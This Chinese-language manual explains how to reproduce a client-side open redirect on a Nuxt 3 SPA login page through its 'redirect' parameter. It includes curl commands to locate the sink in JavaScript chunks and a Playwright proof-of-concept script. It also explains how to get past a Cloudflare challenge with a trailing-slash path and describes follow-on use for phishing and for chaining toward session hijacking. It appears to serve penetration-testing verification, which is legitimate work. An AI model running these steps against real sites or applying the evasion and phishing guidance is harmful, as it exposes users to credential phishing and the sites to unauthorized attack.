# Nuxt3 SPA 登录页 redirect 参数客户端开放重定向 — 复现手册

## 1. 前置条件

- 目标为 Nuxt 3 / Vue SPA，登录路由形如 `/<lang>/login`（本例 `/zh/login`）。
- 前端存在「登录后回跳」逻辑，把 URL query 的 `redirect` 交给 `location.href`。
- 无需账号、无需 Cookie。
- 浏览器需能通过 Cloudflare JS 挑战（正常用户浏览器自动完成）。
- 移动端视口（或移动端 UA）下页头返回按钮才可见；桌面端要靠登录成功回调或已登录态的 mounted 钩子。

## 2. 定位 sink（先看代码再打，避免盲测）

```bash
# 取登录页 HTML，提取 nuxt chunk
curl -sk --noproxy '*' -A "$UA" "https://<TARGET>/<lang>/login/" -o login.html
grep -oE '/_nuxt/[A-Za-z0-9_.-]+\.js' login.html | sort -u | head -50
# 下载 chunk 后找 sink
curl -sk --noproxy '*' "https://<TARGET>/_nuxt/<chunk>.js" -o chunk.js
grep -oE '.{120}location\.href.{120}' chunk.js
grep -oE '.{120}useUrlSearchParams.{120}' chunk.js
```

命中形态（本例的真实代码）：

```js
// Oe = useUrlSearchParams('history')   —— 直接取 query 的 redirect，无任何域名/协议白名单
async function Z(){I.loading=!0;let e=Oe.redirect;e?location.href=e:await _({name:'home'})}
```

触发点三处：
- 移动端页头返回箭头 `onClick: Z`
- 登录成功回调 `await Z()`
- 已登录状态下 mounted `Pe.value && await Z()`（自动跳，无需点击）

## 3. 服务端侧确认参数被原样保留（只作前置，不作结论）

```bash
curl -sk --noproxy '*' -D - -o /dev/null \
  "https://<TARGET>/<lang>/login/?redirect=https://example.com/probe"
# 期望 HTTP/2 200，HTML 的 __NUXT__ / route 状态里 redirect= 原值；title=登录
```

注意：**curl 返回 200 只能说明参数没被服务端拒绝，不能证明跳转成立**（SPA 水合后才执行）。

## 4. 浏览器实测（判据所在）

```python
# pip install playwright && playwright install chromium
from playwright.sync_api import sync_playwright

TARGET = "https://<TARGET>"
LANG   = "/<lang>"          # 例：/zh
PAYLOAD = "https://example.com/probe?x=1"

with sync_playwright() as p:
    b = p.chromium.launch(headless=True, args=["--no-sandbox"])
    ctx = b.new_context(viewport={"width": 390, "height": 844},
                        user_agent=("Mozilla/5.0 (iPhone; CPU iPhone OS 16_0 like Mac OS X) "
                                    "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.0 "
                                    "Mobile/15E148 Safari/604.1"))
    pg = ctx.new_page()
    pg.goto(f"{TARGET}{LANG}/login/?redirect={PAYLOAD}", wait_until="networkidle", timeout=60000)
    print("TITLE =", pg.title())
    # 点页头返回箭头（选择器按实际 DOM 调整：header 内第一个 button / [class*=back] / svg 的父级 button）
    pg.locator("header button").first.click()
    pg.wait_for_timeout(3000)
    print("URL_AFTER =", pg.url)
    b.close()
```

判据：

- `URL_AFTER` 落在 `example.com/probe` → 开放重定向成立。
- 再跑一次协议相对变体 `?redirect=//example.net/probe`，`URL_AFTER=https://example.net/probe` → 证明没有「缺协议就补本站域名」之类的防护。

## 5. 常见失败原因 / 排查

1. **403 + `cf-mitigated: challenge`**：Cloudflare 只拦无尾斜杠的 `/<lang>/login`，脚本客户端拿不到页面。
   解法：改用 `/<lang>/login/`（尾斜杠），同一组件照常加载；浏览器侧过挑战后 canonical 路径也一样命中。
2. **找不到返回按钮**：桌面视口下该按钮可能不渲染。改 390x844 + 移动 UA；或直接登录一次触发 `await Z()`；或先造一个已登录态触发 mounted 自动跳。
3. **点了没跳**：先确认 `wait_until` 足够（SPA 水合 + chunk 下载），再等 2–3s；用 `page.on("framenavigated")` 记录导航，避免异步跳转漏抓。
4. **redirect 被改写成站内路径**：说明该站确有白名单/同源校验，本条不成立（不要硬报）。
5. **只用 curl 测**：会得到「参数被保留」的假阳性。必须浏览器执行 JS 才算验证。

## 6. 影响与后续利用点

- 钓鱼链：受信域名登录页 → 跳外部仿冒页，用户难以分辨。
- 与「登录成功回跳」结合：诱导受害者带着已登录 Cookie 走完流程后落到攻击者域。
- 与本任务其它链组合（前端脚本注入 / DNS 劫持）可放大为会话劫持入口，但本条自身只是导航级重定向，不读取任何凭据。